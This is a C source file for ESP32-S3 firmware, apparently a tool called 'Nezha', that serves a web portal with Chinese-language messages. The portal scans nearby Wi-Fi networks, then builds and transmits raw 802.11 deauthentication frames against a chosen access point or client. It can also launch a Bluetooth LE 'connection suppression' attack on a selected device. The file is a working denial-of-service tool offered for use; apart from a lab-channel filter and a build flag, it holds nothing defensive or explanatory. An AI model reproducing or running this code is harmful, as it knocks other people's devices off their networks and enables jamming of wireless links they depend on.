#include "esp32s3.h"
#include "esp32s3_bluetooth_log.h"
#include "esp32s3_log_stream.h"
#include "esp32s3_network_log.h"

#include "esp_http_server.h"
#include "esp_timer.h"
#include "freertos/FreeRTOS.h"
#include "freertos/semphr.h"
#include "led.h"
#include "nz_80211.h"
#include "nz_portal.h"
#include "soc/rtc_cntl_reg.h"
#include "soc/soc.h"

#include <stdarg.h>
#include <stdio.h>
#include <string.h>

#define NZ_PORTAL_RESPONSE_SIZE 8192u
#define NZ_PORTAL_BLUETOOTH_RESPONSE_SIZE 12288u
#define NZ_PORTAL_QUERY_SIZE 256u
#define NZ_PORTAL_REPLY_DELAY_MILLISECONDS 200u

static const char *TAG = "NezhaPortal";

extern const char _binary_portal_html_start[];

static nz_portal_t s_portal;
static SemaphoreHandle_t s_portal_mutex;
static httpd_handle_t s_portal_http_server;
static char s_portal_response[NZ_PORTAL_RESPONSE_SIZE];
static char s_bluetooth_response[NZ_PORTAL_BLUETOOTH_RESPONSE_SIZE];
static wifi_ap_record_t s_portal_scan_records[NZ_PORTAL_MAX_ACCESS_POINTS];
static uint16_t s_portal_sequence_number;
static uint32_t s_scan_not_before_milliseconds;
static bool s_portal_error;
static nz_led_mode_t s_portal_led_mode = NZ_LED_MODE_OFF;
static bool s_restart_requested;
static uint32_t s_restart_not_before_milliseconds;
static bool s_boot_requested;
static uint32_t s_boot_not_before_milliseconds;

static uint32_t nz_portal_current_time_milliseconds(void) {
    return (uint32_t) (esp_timer_get_time() / 1000);
}

static void nz_portal_lock(void) {
    (void) xSemaphoreTake(s_portal_mutex, portMAX_DELAY);
}

static void nz_portal_unlock(void) {
    (void) xSemaphoreGive(s_portal_mutex);
}

static int nz_portal_hex_value(char character) {
    if (character >= '0' && character <= '9') {
        return character - '0';
    }
    if (character >= 'a' && character <= 'f') {
        return character - 'a' + 10;
    }
    if (character >= 'A' && character <= 'F') {
        return character - 'A' + 10;
    }
    return -1;
}

static void nz_portal_url_decode(char *value) {
    char *read = value;
    char *write = value;

    while (*read != '\0') {
        if (*read == '%' && read[1] != '\0' && read[2] != '\0') {
            int high = nz_portal_hex_value(read[1]);
            int low = nz_portal_hex_value(read[2]);
            if (high >= 0 && low >= 0) {
                *write++ = (char) ((high << 4) | low);
                read += 3;
                continue;
            }
        }
        if (*read == '+') {
            *write++ = ' ';
            ++read;
            continue;
        }
        *write++ = *read++;
    }
    *write = '\0';
}

static bool nz_portal_load_query(httpd_req_t *request, char *query, size_t capacity) {
    size_t length = httpd_req_get_url_query_len(request);

    if (length == 0u) {
        query[0] = '\0';
        return true;
    }
    if (length >= capacity) {
        return false;
    }
    return httpd_req_get_url_query_str(request, query, capacity) == ESP_OK;
}

static bool nz_portal_query_value(const char *query,
                                  const char *key,
                                  char *value,
                                  size_t capacity) {
    if (query == NULL || query[0] == '\0') {
        return false;
    }
    if (httpd_query_key_value(query, key, value, capacity) != ESP_OK) {
        return false;
    }
    nz_portal_url_decode(value);
    return true;
}

static bool nz_portal_parse_unsigned(const char *text,
                                     unsigned long maximum,
                                     unsigned long *output) {
    unsigned long value = 0;

    if (text == NULL || text[0] == '\0' || output == NULL) {
        return false;
    }
    for (const char *cursor = text; *cursor != '\0'; ++cursor) {
        if (*cursor < '0' || *cursor > '9') {
            return false;
        }
        value = value * 10u + (unsigned long) (*cursor - '0');
        if (value > maximum) {
            return false;
        }
    }
    *output = value;
    return true;
}

static size_t nz_portal_bluetooth_append(char *output,
                                         size_t capacity,
                                         size_t used,
                                         const char *format,
                                         ...) {
    va_list arguments;
    int written;

    if (output == NULL || capacity == 0u || used >= capacity) {
        return used;
    }
    va_start(arguments, format);
    written = vsnprintf(output + used, capacity - used, format, arguments);
    va_end(arguments);
    if (written < 0) {
        return used;
    }
    if ((size_t) written >= capacity - used) {
        return capacity - 1u;
    }
    return used + (size_t) written;
}

static esp_err_t nz_portal_send_json(httpd_req_t *request) {
    (void) httpd_resp_set_type(request, "application/json; charset=utf-8");
    (void) httpd_resp_set_hdr(request, "Cache-Control", "no-store");
    return httpd_resp_send(request, s_portal_response, HTTPD_RESP_USE_STRLEN);
}

static esp_err_t nz_portal_send_result(httpd_req_t *request, bool success, const char *message) {
    (void) nz_portal_format_result_json(success,
                                        message,
                                        s_portal_response,
                                        sizeof(s_portal_response));
    return nz_portal_send_json(request);
}

static esp_err_t nz_portal_handle_root(httpd_req_t *request) {
    (void) httpd_resp_set_type(request, "text/html; charset=utf-8");
    (void) httpd_resp_set_hdr(request, "Cache-Control", "no-store");
    return httpd_resp_send(request, _binary_portal_html_start, HTTPD_RESP_USE_STRLEN);
}

static esp_err_t nz_portal_handle_status(httpd_req_t *request) {
    uint32_t current_time_milliseconds = nz_portal_current_time_milliseconds();

    nz_portal_lock();
    (void) nz_portal_format_status_json(&s_portal,
                                        NEZHA_ENABLE_ACTIVE_TX != 0,
                                        NEZHA_ESP32S3_RAW_DEAUTH_BACKEND != 0,
                                        current_time_milliseconds,
                                        s_portal_response,
                                        sizeof(s_portal_response));
    nz_portal_unlock();

    return nz_portal_send_json(request);
}

static esp_err_t nz_portal_handle_access_points(httpd_req_t *request) {
    nz_portal_lock();
    (void) nz_portal_format_access_points_json(&s_portal,
                                               s_portal_response,
                                               sizeof(s_portal_response));
    nz_portal_unlock();

    return nz_portal_send_json(request);
}

static esp_err_t nz_portal_handle_scan(httpd_req_t *request) {
    bool accepted = false;
    uint32_t current_time_milliseconds = nz_portal_current_time_milliseconds();

    nz_portal_lock();
    if (!s_portal.attack.active && !s_portal.scanning && !s_portal.scan_requested) {
        s_portal.scan_requested = true;
        s_portal.scanning = true;
        s_portal.scan_completed = false;
        s_scan_not_before_milliseconds =
            current_time_milliseconds + NZ_PORTAL_REPLY_DELAY_MILLISECONDS;
        s_portal_error = false;
        nz_portal_set_message(&s_portal, "正在扫描附近 Wi-Fi…");
        accepted = true;
    }
    nz_portal_unlock();

    if (accepted) {
        ESP_LOGI(TAG, "收到扫描请求，正在准备扫描");
        return nz_portal_send_result(request, true, "扫描已开始，请稍候");
    }
    return nz_portal_send_result(request, false, "当前正忙，无法开始扫描");
}

static const char *nz_portal_attack_error_text(nz_result_t result) {
    switch (result) {
        case NZ_ERR_NOT_FOUND:
            return "目标网络不存在，请重新扫描";
        case NZ_ERR_STATE:
            return "当前正在扫描或已有 Deauth 进行中";
        case NZ_ERR_INVALID_ARG:
            return "参数无效";
        default:
            return "当前无法开始 Deauth";
    }
}

static esp_err_t nz_portal_handle_start(httpd_req_t *request) {
    char query[NZ_PORTAL_QUERY_SIZE];
    char value[48];
    unsigned long index_value = 0;
    unsigned long seconds_value = NZ_PORTAL_DEFAULT_ATTACK_SECONDS;
    nz_mac_address_t station;
    const nz_mac_address_t *station_pointer = NULL;
    uint32_t current_time_milliseconds = nz_portal_current_time_milliseconds();
    char attack_network[NZ_PORTAL_SSID_MAX_LENGTH + 1u];
    uint8_t attack_channel = 0;
    nz_result_t result;
    bool success = false;

    memset(attack_network, 0, sizeof(attack_network));
    if (NEZHA_ENABLE_ACTIVE_TX == 0 || NEZHA_ESP32S3_RAW_DEAUTH_BACKEND == 0) {
        return nz_portal_send_result(request, false, "当前构建未启用原始 Deauth 发送");
    }
    if (!nz_portal_load_query(request, query, sizeof(query))) {
        return nz_portal_send_result(request, false, "请求参数过长");
    }
    if (!nz_portal_query_value(query, "index", value, sizeof(value)) ||
        !nz_portal_parse_unsigned(value, NZ_PORTAL_MAX_ACCESS_POINTS, &index_value)) {
        return nz_portal_send_result(request, false, "缺少有效的目标网络索引");
    }
    if (nz_portal_query_value(query, "seconds", value, sizeof(value)) &&
        !nz_portal_parse_unsigned(value, NZ_PORTAL_MAX_ATTACK_SECONDS, &seconds_value)) {
        return nz_portal_send_result(request, false, "持续时间必须在 5 到 60 秒之间");
    }
    if (nz_portal_query_value(query, "station", value, sizeof(value)) && value[0] != '\0') {
        if (!nz_mac_address_parse(value, &station)) {
            return nz_portal_send_result(request, false, "终端 MAC 格式无效");
        }
        station_pointer = &station;
    }

    nz_portal_lock();
    result = nz_portal_begin_attack(&s_portal,
                                    (size_t) index_value,
                                    station_pointer,
                                    (uint32_t) seconds_value,
                                    current_time_milliseconds);
    if (result == NZ_OK) {
        s_portal.attack.next_send_time_milliseconds =
            current_time_milliseconds + NZ_PORTAL_REPLY_DELAY_MILLISECONDS;
        s_portal_error = false;
        nz_portal_set_message(&s_portal, "Deauth 已开始，正在切换到目标信道");
        memcpy(attack_network, s_portal.attack.ssid, sizeof(attack_network));
        attack_channel = s_portal.attack.channel;
        success = true;
    } else {
        nz_portal_set_message(&s_portal, nz_portal_attack_error_text(result));
    }
    nz_portal_unlock();

    if (success) {
        ESP_LOGI(TAG,
                 "开始反认证：网络=%s，目标信道=%u",
                 attack_network,
                 (unsigned) attack_channel);
        return nz_portal_send_result(request, true, "Deauth 已开始");
    }
    return nz_portal_send_result(request, false, nz_portal_attack_error_text(result));
}

static esp_err_t nz_portal_handle_stop(httpd_req_t *request) {
    bool accepted = false;

    nz_portal_lock();
    if (s_portal.attack.active) {
        s_portal.attack_stop_requested = true;
        nz_portal_set_message(&s_portal, "正在停止 Deauth…");
        accepted = true;
    }
    nz_portal_unlock();

    if (accepted) {
        ESP_LOGI(TAG, "收到停止反认证请求");
        return nz_portal_send_result(request, true, "正在停止 Deauth");
    }
    return nz_portal_send_result(request, false, "当前没有进行中的 Deauth");
}

static esp_err_t nz_portal_handle_restart(httpd_req_t *request) {
    uint32_t current_time_milliseconds = nz_portal_current_time_milliseconds();

    nz_portal_lock();
    s_restart_requested = true;
    s_restart_not_before_milliseconds =
        current_time_milliseconds + NZ_PORTAL_REPLY_DELAY_MILLISECONDS;
    nz_portal_set_message(&s_portal, "设备即将热重启…");
    nz_portal_unlock();

    ESP_LOGI(TAG, "收到热重启请求");
    return nz_portal_send_result(request, true, "设备即将热重启");
}

static esp_err_t nz_portal_handle_boot(httpd_req_t *request) {
    uint32_t current_time_milliseconds = nz_portal_current_time_milliseconds();

    nz_portal_lock();
    s_boot_requested = true;
    s_boot_not_before_milliseconds = current_time_milliseconds + NZ_PORTAL_REPLY_DELAY_MILLISECONDS;
    nz_portal_set_message(&s_portal, "设备即将重启并进入 BOOT 下载模式…");
    nz_portal_unlock();

    ESP_LOGI(TAG, "收到 BOOT 下载模式请求");
    return nz_portal_send_result(request, true, "设备即将重启并进入 BOOT 下载模式");
}

static esp_err_t nz_portal_handle_bluetooth(httpd_req_t *request) {
    nz_bluetooth_log_device_snapshot_t devices[NZ_BLUETOOTH_LOG_SNAPSHOT_DEVICE_LIMIT];
    nz_bluetooth_log_attack_snapshot_t attack;
    char escaped_target_name[NZ_BLUETOOTH_LOG_NAME_SIZE * 6u + 1u];
    char escaped_target_address[NZ_BLUETOOTH_LOG_ADDRESS_TEXT_SIZE];
    size_t device_count;
    size_t used = 0;
    const size_t capacity = sizeof(s_bluetooth_response);

    device_count =
        nz_esp32s3_bluetooth_log_device_snapshot(devices, NZ_BLUETOOTH_LOG_SNAPSHOT_DEVICE_LIMIT);
    nz_esp32s3_bluetooth_log_attack_snapshot(&attack);
    nz_portal_json_escape(escaped_target_name, sizeof(escaped_target_name), attack.target_name);
    nz_portal_json_escape(escaped_target_address,
                          sizeof(escaped_target_address),
                          attack.target_address);
    used = nz_portal_bluetooth_append(
        s_bluetooth_response,
        capacity,
        used,
        "{\"ok\":true,\"active\":%s,\"target_address\":\"%s\",\"target_name\":\"%s\","
        "\"target_address_type\":%u,\"seconds_left\":%u,\"attempts\":%u,"
        "\"connections\":%u,\"devices\":[",
        attack.active ? "true" : "false",
        escaped_target_address,
        escaped_target_name,
        (unsigned) attack.target_address_type,
        (unsigned) attack.seconds_left,
        (unsigned) attack.attempts,
        (unsigned) attack.connections);
    for (size_t index = 0; index < device_count; ++index) {
        char escaped_name[NZ_BLUETOOTH_LOG_NAME_SIZE * 6u + 1u];

        nz_portal_json_escape(escaped_name, sizeof(escaped_name), devices[index].name);
        used = nz_portal_bluetooth_append(
            s_bluetooth_response,
            capacity,
            used,
            "%s{\"address\":\"%s\",\"address_type\":%u,\"name\":\"%s\",\"rssi\":%d}",
            index == 0u ? "" : ",",
            devices[index].address,
            (unsigned) devices[index].address_type,
            escaped_name,
            (int) devices[index].rssi);
    }
    used = nz_portal_bluetooth_append(s_bluetooth_response, capacity, used, "]}");
    if (used >= capacity - 1u) {
        return nz_portal_send_result(request, false, "蓝牙设备列表过长，无法返回");
    }
    (void) httpd_resp_set_type(request, "application/json; charset=utf-8");
    (void) httpd_resp_set_hdr(request, "Cache-Control", "no-store");
    return httpd_resp_send(request, s_bluetooth_response, HTTPD_RESP_USE_STRLEN);
}

static esp_err_t nz_portal_handle_bluetooth_start(httpd_req_t *request) {
    char query[NZ_PORTAL_QUERY_SIZE];
    char address[NZ_BLUETOOTH_LOG_ADDRESS_TEXT_SIZE];
    char value[16];
    unsigned long address_type = 0;
    unsigned long seconds = 15;
    nz_result_t result;
    const char *message;

    if (!nz_portal_load_query(request, query, sizeof(query))) {
        return nz_portal_send_result(request, false, "请求参数过长");
    }
    if (!nz_portal_query_value(query, "address", address, sizeof(address))) {
        return nz_portal_send_result(request, false, "缺少蓝牙目标地址");
    }
    if (!nz_portal_query_value(query, "type", value, sizeof(value)) ||
        !nz_portal_parse_unsigned(value, 3, &address_type)) {
        return nz_portal_send_result(request, false, "缺少有效的蓝牙地址类型");
    }
    if (nz_portal_query_value(query, "seconds", value, sizeof(value)) &&
        (!nz_portal_parse_unsigned(value, 60, &seconds) || seconds < 5u)) {
        return nz_portal_send_result(request, false, "持续时间必须在 5 到 60 秒之间");
    }
    result =
        nz_esp32s3_bluetooth_log_start_attack(address, (unsigned) address_type, (unsigned) seconds);
    switch (result) {
        case NZ_OK:
            message = "BLE 连接压制已开始";
            break;
        case NZ_ERR_NOT_FOUND:
            message = "目标已不在蓝牙列表中，请刷新后重试";
            break;
        case NZ_ERR_INVALID_MAC_ADDRESS:
            message = "蓝牙地址格式无效";
            break;
        case NZ_ERR_INVALID_ARG:
            message = "蓝牙参数无效或目标不支持连接";
            break;
        case NZ_ERR_STATE:
            message = "蓝牙尚未就绪、正在攻击或当前无法开始";
            break;
        case NZ_ERR_BACKEND:
            message = "蓝牙连接任务不可用";
            break;
        default:
            message = "无法开始 BLE 连接压制";
            break;
    }
    return nz_portal_send_result(request, result == NZ_OK, message);
}

static esp_err_t nz_portal_handle_bluetooth_stop(httpd_req_t *request) {
    if (nz_esp32s3_bluetooth_log_stop_attack()) {
        return nz_portal_send_result(request, true, "正在停止 BLE 连接压制");
    }
    return nz_portal_send_result(request, false, "当前没有进行中的 BLE 连接压制");
}

static esp_err_t nz_portal_handle_log_socket(httpd_req_t *request) {
    httpd_ws_frame_t frame;
    uint8_t payload[64];
    esp_err_t result;

    if (request->method == HTTP_GET) {
        ESP_LOGI(TAG, "实时日志客户端已连接");
        nz_esp32s3_network_log_report();
        nz_esp32s3_bluetooth_log_report();
        return ESP_OK;
    }
    memset(&frame, 0, sizeof(frame));
    result = httpd_ws_recv_frame(request, &frame, 0);
    if (result != ESP_OK) {
        return result;
    }
    if (frame.len == 0u) {
        return ESP_OK;
    }
    if (frame.len > sizeof(payload)) {
        return ESP_FAIL;
    }
    frame.payload = payload;
    return httpd_ws_recv_frame(request, &frame, frame.len);
}

static bool nz_portal_switch_channel(uint8_t channel) {
    bool changed = false;
    esp_err_t result;
    uint8_t primary_channel = 0;
    wifi_second_chan_t secondary_channel = WIFI_SECOND_CHAN_NONE;
    uint8_t current_channel;

    nz_portal_lock();
    current_channel = s_portal.current_channel;
    nz_portal_unlock();
    if (channel == current_channel) {
        return true;
    }

    result = esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
    if (result == ESP_OK && esp_wifi_get_channel(&primary_channel, &secondary_channel) == ESP_OK &&
        primary_channel == channel) {
        changed = true;
    } else {
        wifi_config_t access_point_configuration;
        memset(&access_point_configuration, 0, sizeof(access_point_configuration));
        if (esp_wifi_get_config(WIFI_IF_AP, &access_point_configuration) == ESP_OK) {
            access_point_configuration.ap.channel = channel;
            result = esp_wifi_set_config(WIFI_IF_AP, &access_point_configuration);
            if (result == ESP_OK &&
                esp_wifi_get_channel(&primary_channel, &secondary_channel) == ESP_OK &&
                primary_channel == channel) {
                changed = true;
            }
        }
    }
    if (!changed) {
        ESP_LOGW(TAG, "信道 %u 无法通过 CSA 切换，回退为主动断开已连接终端", (unsigned) channel);
        (void) esp_wifi_deauth_sta(0);
        vTaskDelay(pdMS_TO_TICKS(60));
        result = esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
        if (result == ESP_OK &&
            esp_wifi_get_channel(&primary_channel, &secondary_channel) == ESP_OK &&
            primary_channel == channel) {
            changed = true;
        }
    }
    if (changed) {
        nz_portal_lock();
        s_portal.current_channel = channel;
        nz_portal_unlock();
        ESP_LOGI(TAG, "已切换到目标信道 %u", (unsigned) channel);
    }
    return changed;
}

static uint16_t nz_portal_next_sequence_number(void) {
    uint16_t sequence_number = s_portal_sequence_number;

    s_portal_sequence_number = (uint16_t) ((s_portal_sequence_number + 1u) & NZ_80211_SEQUENCE_MAX);
    return sequence_number;
}

static void nz_portal_send_deauth_frames(const nz_portal_attack_t *attack) {
    uint8_t frame[NZ_80211_DEAUTH_FRAME_LENGTH];
    size_t frame_length = 0;
    uint32_t sent = 0;
    uint32_t failed = 0;
    nz_result_t result;

    if (attack == NULL) {
        return;
    }

    if (attack->broadcast) {
        nz_mac_address_t broadcast;
        memset(broadcast.octets, 0xff, sizeof(broadcast.octets));
        result = nz_80211_build_deauth_frame(&broadcast,
                                             &attack->bssid,
                                             &attack->bssid,
                                             nz_portal_next_sequence_number(),
                                             (uint16_t) NZ_80211_REASON_CLASS3,
                                             frame,
                                             sizeof(frame),
                                             &frame_length);
        if (result == NZ_OK) {
            if (esp_wifi_80211_tx(WIFI_IF_STA, frame, (int) frame_length, false) == ESP_OK) {
                ++sent;
            } else {
                ++failed;
            }
        } else {
            ++failed;
        }
    } else {
        result = nz_80211_build_deauth_frame(&attack->station,
                                             &attack->bssid,
                                             &attack->bssid,
                                             nz_portal_next_sequence_number(),
                                             (uint16_t) NZ_80211_REASON_CLASS3,
                                             frame,
                                             sizeof(frame),
                                             &frame_length);
        if (result == NZ_OK) {
            if (esp_wifi_80211_tx(WIFI_IF_STA, frame, (int) frame_length, false) == ESP_OK) {
                ++sent;
            } else {
                ++failed;
            }
        } else {
            ++failed;
        }

        result = nz_80211_build_deauth_frame(&attack->bssid,
                                             &attack->station,
                                             &attack->bssid,
                                             nz_portal_next_sequence_number(),
                                             (uint16_t) NZ_80211_REASON_CLASS3,
                                             frame,
                                             sizeof(frame),
                                             &frame_length);
        if (result == NZ_OK) {
            if (esp_wifi_80211_tx(WIFI_IF_STA, frame, (int) frame_length, false) == ESP_OK) {
                ++sent;
            } else {
                ++failed;
            }
        } else {
            ++failed;
        }
    }

    nz_portal_lock();
    s_portal.attack.frames_sent += sent;
    s_portal.attack.frames_failed += failed;
    if (s_portal.attack.frames_sent == 0u && s_portal.attack.frames_failed >= 3u) {
        s_portal.attack_stop_requested = true;
        s_portal_error = true;
        nz_portal_set_message(&s_portal, "驱动拒绝 deauth 帧，请确认 RAW_DEAUTH 后端已启用");
    }
    nz_portal_unlock();
}

static void nz_portal_scan_networks(void) {
    wifi_scan_config_t scan_configuration;
    nz_portal_access_point_t access_points[NZ_PORTAL_MAX_ACCESS_POINTS];
    size_t access_point_count = 0;
    uint16_t record_count = 0;
    esp_err_t result;
    char message[96];

    memset(&scan_configuration, 0, sizeof(scan_configuration));
    scan_configuration.ssid = NULL;
    scan_configuration.bssid = NULL;
    scan_configuration.channel = 0;
    scan_configuration.show_hidden = false;
    scan_configuration.scan_type = WIFI_SCAN_TYPE_ACTIVE;
    scan_configuration.scan_time.active.min = 80;
    scan_configuration.scan_time.active.max = 150;

    result = esp_wifi_scan_start(&scan_configuration, true);
    if (result != ESP_OK) {
        nz_portal_lock();
        s_portal.scanning = false;
        s_portal.scan_requested = false;
        s_portal_error = true;
        nz_portal_set_message(&s_portal, "扫描失败，请稍后重试");
        nz_portal_unlock();
        ESP_LOGW(TAG, "扫描失败");
        return;
    }

    if (esp_wifi_scan_get_ap_num(&record_count) == ESP_OK &&
        record_count > NZ_PORTAL_MAX_ACCESS_POINTS) {
        record_count = (uint16_t) NZ_PORTAL_MAX_ACCESS_POINTS;
    }
    if (record_count > 0u) {
        result = esp_wifi_scan_get_ap_records(&record_count, s_portal_scan_records);
        if (result != ESP_OK) {
            record_count = 0;
        }
    }

    memset(access_points, 0, sizeof(access_points));
    for (uint16_t index = 0; index < record_count; ++index) {
        const wifi_ap_record_t *record = &s_portal_scan_records[index];
        nz_portal_access_point_t *access_point;

        if (record->primary < NZ_LAB_CHANNEL_MIN || record->primary > NZ_LAB_CHANNEL_MAX) {
            continue;
        }
        access_point = &access_points[access_point_count];
        if (record->ssid[0] == '\0') {
            (void) snprintf(access_point->ssid, sizeof(access_point->ssid), "隐藏网络");
        } else {
            (void) snprintf(access_point->ssid,
                            sizeof(access_point->ssid),
                            "%.32s",
                            (const char *) record->ssid);
        }
        memcpy(access_point->bssid.octets, record->bssid, NZ_MAC_ADDRESS_LENGTH);
        access_point->channel = record->primary;
        access_point->rssi = record->rssi;
        access_point->encrypted = record->authmode != WIFI_AUTH_OPEN;
        ++access_point_count;
    }
    (void) esp_wifi_clear_ap_list();

    nz_portal_lock();
    {
        uint8_t primary_channel = 0;
        wifi_second_chan_t secondary_channel = WIFI_SECOND_CHAN_NONE;
        if (esp_wifi_get_channel(&primary_channel, &secondary_channel) == ESP_OK) {
            s_portal.current_channel = primary_channel;
        }
    }
    nz_portal_set_scan_results(&s_portal, access_points, access_point_count);
    s_portal.scanning = false;
    s_portal.scan_requested = false;
    s_portal_error = false;
    (void) snprintf(message,
                    sizeof(message),
                    "扫描完成，找到 %u 个网络",
                    (unsigned) access_point_count);
    nz_portal_set_message(&s_portal, message);
    nz_portal_unlock();
    ESP_LOGI(TAG, "扫描完成，发现 %u 个网络", (unsigned) access_point_count);
}

static void nz_portal_update_led(void) {
    nz_led_mode_t mode = NZ_LED_MODE_IDLE;

    nz_portal_lock();
    if (s_portal_error) {
        mode = NZ_LED_MODE_ERROR;
    } else if (s_portal.scanning) {
        mode = NZ_LED_MODE_SCAN;
    } else if (s_portal.attack.active) {
        mode = NZ_LED_MODE_ATTACK;
    }
    nz_portal_unlock();
    if (mode == NZ_LED_MODE_IDLE && nz_esp32s3_bluetooth_log_attack_is_active()) {
        mode = NZ_LED_MODE_ATTACK;
    }

    if (mode != s_portal_led_mode) {
        s_portal_led_mode = mode;
        nz_led_set_mode(mode);
    }
}

void nz_esp32s3_portal_poll(void) {
    uint32_t current_time_milliseconds;
    bool should_restart = false;
    bool should_boot = false;
    bool should_scan = false;
    bool should_stop_attack = false;
    bool attack_due = false;
    nz_portal_attack_t attack;
    uint8_t target_channel = 0;

    if (s_portal_mutex == NULL) {
        return;
    }
    current_time_milliseconds = nz_portal_current_time_milliseconds();

    nz_portal_lock();
    if (s_restart_requested &&
        (int32_t) (current_time_milliseconds - s_restart_not_before_milliseconds) >= 0) {
        should_restart = true;
    }
    if (s_boot_requested &&
        (int32_t) (current_time_milliseconds - s_boot_not_before_milliseconds) >= 0) {
        should_boot = true;
    }
    if (s_portal.scan_requested && !s_portal.attack.active &&
        (int32_t) (current_time_milliseconds - s_scan_not_before_milliseconds) >= 0) {
        s_portal.scan_requested = false;
        s_portal.scanning = true;
        nz_portal_set_message(&s_portal, "正在扫描附近 Wi-Fi…");
        should_scan = true;
    }
    if (s_portal.attack.active) {
        if (s_portal.attack_stop_requested ||
            nz_portal_attack_expired(&s_portal, current_time_milliseconds)) {
            should_stop_attack = true;
        } else if (nz_portal_attack_due(&s_portal, current_time_milliseconds)) {
            attack_due = true;
            attack = s_portal.attack;
            target_channel = attack.channel;
            s_portal.attack.next_send_time_milliseconds =
                current_time_milliseconds + NZ_PORTAL_DEAUTH_INTERVAL_MILLISECONDS;
        }
    }
    nz_portal_unlock();

    if (should_restart) {
        ESP_LOGW(TAG, "正在执行热重启");
        esp_restart();
        return;
    }

    if (should_boot) {
        ESP_LOGW(TAG, "正在进入 BOOT 下载模式");
        REG_WRITE(RTC_CNTL_OPTION1_REG, RTC_CNTL_FORCE_DOWNLOAD_BOOT);
        esp_restart();
        return;
    }

    if (should_scan) {
        ESP_LOGI(TAG, "开始扫描附近无线网络");
        nz_portal_scan_networks();
        nz_portal_update_led();
        return;
    }

    if (should_stop_attack) {
        char message[96];
        uint32_t sent;
        uint32_t failed;
        bool was_stop_requested;
        bool had_error;

        nz_portal_lock();
        was_stop_requested = s_portal.attack_stop_requested;
        sent = s_portal.attack.frames_sent;
        failed = s_portal.attack.frames_failed;
        had_error = s_portal_error;
        nz_portal_end_attack(&s_portal);
        if (had_error) {
            nz_portal_unlock();
            nz_portal_update_led();
            return;
        }
        if (was_stop_requested) {
            (void) snprintf(message,
                            sizeof(message),
                            "Deauth 已停止：成功 %lu 帧，失败 %lu 帧",
                            (unsigned long) sent,
                            (unsigned long) failed);
        } else {
            (void) snprintf(message,
                            sizeof(message),
                            "Deauth 已结束：成功 %lu 帧，失败 %lu 帧",
                            (unsigned long) sent,
                            (unsigned long) failed);
        }
        nz_portal_set_message(&s_portal, message);
        nz_portal_unlock();
        ESP_LOGI(TAG,
                 "反认证结束：成功 %lu 帧，失败 %lu 帧",
                 (unsigned long) sent,
                 (unsigned long) failed);
        nz_portal_update_led();
        return;
    }

    if (attack_due) {
        if (!nz_portal_switch_channel(target_channel)) {
            nz_portal_lock();
            nz_portal_set_message(&s_portal, "无法切换到目标信道，Deauth 已停止");
            s_portal_error = true;
            nz_portal_end_attack(&s_portal);
            nz_portal_unlock();
            ESP_LOGW(TAG, "无法切换到目标信道 %u", (unsigned) target_channel);
            nz_portal_update_led();
            return;
        }
        nz_portal_send_deauth_frames(&attack);
    }
    nz_portal_update_led();
}

static const httpd_uri_t s_portal_routes[] = {
    {
        .uri = "/",
        .method = HTTP_GET,
        .handler = nz_portal_handle_root,
        .user_ctx = NULL,
    },
    {
        .uri = "/api/status",
        .method = HTTP_GET,
        .handler = nz_portal_handle_status,
        .user_ctx = NULL,
    },
    {
        .uri = "/api/aps",
        .method = HTTP_GET,
        .handler = nz_portal_handle_access_points,
        .user_ctx = NULL,
    },
    {
        .uri = "/api/scan",
        .method = HTTP_GET,
        .handler = nz_portal_handle_scan,
        .user_ctx = NULL,
    },
    {
        .uri = "/api/start",
        .method = HTTP_GET,
        .handler = nz_portal_handle_start,
        .user_ctx = NULL,
    },
    {
        .uri = "/api/stop",
        .method = HTTP_GET,
        .handler = nz_portal_handle_stop,
        .user_ctx = NULL,
    },
    {
        .uri = "/api/restart",
        .method = HTTP_POST,
        .handler = nz_portal_handle_restart,
        .user_ctx = NULL,
    },
    {
        .uri = "/api/boot",
        .method = HTTP_POST,
        .handler = nz_portal_handle_boot,
        .user_ctx = NULL,
    },
    {
        .uri = "/api/ble",
        .method = HTTP_GET,
        .handler = nz_portal_handle_bluetooth,
        .user_ctx = NULL,
    },
    {
        .uri = "/api/ble/start",
        .method = HTTP_GET,
        .handler = nz_portal_handle_bluetooth_start,
        .user_ctx = NULL,
    },
    {
        .uri = "/api/ble/stop",
        .method = HTTP_GET,
        .handler = nz_portal_handle_bluetooth_stop,
        .user_ctx = NULL,
    },
    {
        .uri = "/ws/logs",
        .method = HTTP_GET,
        .handler = nz_portal_handle_log_socket,
        .user_ctx = NULL,
        .is_websocket = true,
    },
};

nz_result_t nz_esp32s3_portal_init(void) {
    httpd_config_t http_configuration = HTTPD_DEFAULT_CONFIG();
    uint8_t primary_channel = 0;
    wifi_second_chan_t secondary_channel = WIFI_SECOND_CHAN_NONE;

    s_portal_mutex = xSemaphoreCreateMutex();
    if (s_portal_mutex == NULL) {
        return NZ_ERR_BACKEND;
    }
    nz_portal_init(&s_portal);
    if (esp_wifi_get_channel(&primary_channel, &secondary_channel) == ESP_OK) {
        s_portal.current_channel = primary_channel;
    }
    s_scan_not_before_milliseconds = 0;
    s_portal_error = false;
    s_restart_requested = false;
    s_restart_not_before_milliseconds = 0;
    s_boot_requested = false;
    s_boot_not_before_milliseconds = 0;
    s_portal_led_mode = NZ_LED_MODE_OFF;

    http_configuration.stack_size = 8192;
    http_configuration.lru_purge_enable = true;
    http_configuration.max_uri_handlers = 16;
    http_configuration.server_port = NZ_PORTAL_HTTP_PORT;
    if (httpd_start(&s_portal_http_server, &http_configuration) != ESP_OK) {
        return NZ_ERR_BACKEND;
    }
    for (size_t index = 0; index < sizeof(s_portal_routes) / sizeof(s_portal_routes[0]); ++index) {
        if (httpd_register_uri_handler(s_portal_http_server, &s_portal_routes[index]) != ESP_OK) {
            (void) httpd_stop(s_portal_http_server);
            s_portal_http_server = NULL;
            return NZ_ERR_BACKEND;
        }
    }
    nz_esp32s3_log_stream_attach(s_portal_http_server);
    nz_esp32s3_network_log_init();
    nz_esp32s3_bluetooth_log_init();
    nz_portal_set_message(&s_portal, "门户已就绪，请扫描附近 Wi-Fi");
    return NZ_OK;
}
